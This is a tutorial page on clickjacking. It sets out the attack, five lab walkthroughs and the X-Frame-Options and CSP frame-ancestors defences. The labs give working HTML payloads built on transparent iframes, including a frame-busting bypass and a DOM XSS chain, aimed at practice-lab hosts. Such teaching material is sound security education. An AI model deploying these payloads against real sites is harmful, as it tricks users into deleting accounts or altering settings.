[Home](../README.md) / [Web security](README.md) / Browser attacks

# Clickjacking

| Reference | Details |
|---|---|
| **Summary** | A transparent frame causes a user to select a control on another site without realizing it. |
| **Impact** | Unintended actions, such as account deletion or settings changes. |
| **Typical severity** | Low to Medium |
| **CWE** | [CWE-1021](https://cwe.mitre.org/data/definitions/1021.html) |
| **OWASP Top 10 (2025)** | A06 Insecure Design |
| **Where to test** | State-changing pages without `frame-ancestors` or `X-Frame-Options` |
| **Tools** | Clickbandit |
| **Remediation** | Send `Content-Security-Policy: frame-ancestors 'none'`. |
| **Practice** | 5 step-by-step labs |

**On this page:** [Description](#description) · [Impact](#impact) · [Labs](#labs) · [Clickbandit](#clickbandit) · [Mitigation](#mitigation)

## Description

The attacker loads a real site in an invisible frame and places it over a decoy page. The victim clicks "Win a prize" but really presses a button on the hidden site.

**Difference from CSRF:** clickjacking needs the victim to click. CSRF sends a complete request without that click.

## Impact

- Deletion of accounts or changes to settings through the victim's own click.
- Unwanted purchases, likes, follows or permissions.
- Forms submitted with the attacker's values.
- It works even when the site uses CSRF tokens, because the real page sends the request.

## Labs

Select a lab to open its steps.

<details>
<summary><b>Lab 1: Basic clickjacking with CSRF token protection</b></summary>

**Goal:** Make the victim delete their account.

**Method:** The target page is loaded in a transparent frame above a decoy.

**Steps**

1. Log in and find the **Delete account** button.
2. Put this on the exploit server:

```html
<style>
iframe { position:relative; width:1500px; height:700px; opacity:0.1; z-index:2; }
div { position:absolute; top:535px; left:220px; z-index:1; }
</style>
<div>CLICK ME</div>
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/my-account"></iframe>
```

3. Adjust `top` and `left` until "CLICK ME" sits under the button.
4. Lower the opacity to hide the frame, then deliver it.

</details>

<details>
<summary><b>Lab 2: Prefilled form</b></summary>

**Goal:** Change the victim's email address with one click.

**Method:** The form accepts a value from the URL, so the victim only has to select **Update email**.

**Steps**

1. Use the basic template with `top:490px`.
2. Change the frame to:

```html
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/my-account?email=hacker@attacker-website.com"></iframe>
```

3. Align the button and deliver it.

</details>

<details>
<summary><b>Lab 3: Frame busting script</b></summary>

**Goal:** Do the same although the page refuses to be framed.

**Method:** The page uses a frame-busting script. The `sandbox` attribute disables the script but still permits forms.

**Steps**

1. Try the previous lab's page. The site breaks out of the frame.
2. Add `sandbox="allow-forms"`. Without `allow-top-navigation`, it can't escape:

```html
<iframe sandbox="allow-forms" src="https://YOUR-LAB-ID.web-security-academy.net/my-account?email=hacker@attacker-website.com"></iframe>
```

3. Align the button and deliver it.

These scripts may check that the page is the top window, make frames visible, block clicks on invisible frames or warn the user.

</details>

<details>
<summary><b>Lab 4: Combined with DOM XSS</b></summary>

**Goal:** Call `print()` with the victim's click.

**Method:** The feedback form contains DOM XSS in the name field, which is triggered by the click.

**Steps**

1. Use the template with `top:815px; left:40px`.
2. Change the frame to:

```html
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/feedback?name=<img src=1 onerror=print()>&email=hacker@attacker-website.com&subject=test&message=test#feedbackResult"></iframe>
```

3. Align the button with **Submit feedback** and deliver it.

</details>

<details>
<summary><b>Lab 5: Several clicks</b></summary>

**Goal:** Delete an account that asks "Are you sure?"

**Method:** Two decoy elements capture the two required clicks.

**Steps**

1. Put this on the exploit server:

```html
<style>
iframe { position:relative; width:1000px; height:900px; opacity:0.1; z-index:2; }
.firstClick, .secondClick { position:absolute; top:515px; left:50px; z-index:1; }
.secondClick { top:315px; left:210px; }
</style>
<div class="firstClick">CLICK ME FIRST</div>
<div class="secondClick">CLICK ME NEXT</div>
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/my-account"></iframe>
```

2. Align the first with **Delete account** and the second with **Yes**.
3. Deliver it.

</details>

## Clickbandit

Burp's [Clickbandit](https://portswigger.net/burp/documentation/desktop/tools/clickbandit) records your clicks and builds the proof of concept for you.

## Mitigation

Frame busting scripts are not enough. Use response headers.

### X-Frame-Options

```http
X-Frame-Options: deny
X-Frame-Options: sameorigin
```

Choose one. An older `allow-from` option exists, but modern browsers do not support it.

### Content Security Policy

```http
Content-Security-Policy: frame-ancestors 'none';
Content-Security-Policy: frame-ancestors 'self';
Content-Security-Policy: frame-ancestors normal-website.com;
```

Choose one. `'none'` works like `deny`, and `'self'` is similar to `sameorigin`. Test the policy and use it as one of several layers.

---

Previous: [Cross-site request forgery (CSRF)](23-csrf.md) | Next: [Cross-origin resource sharing (CORS)](25-cors.md)
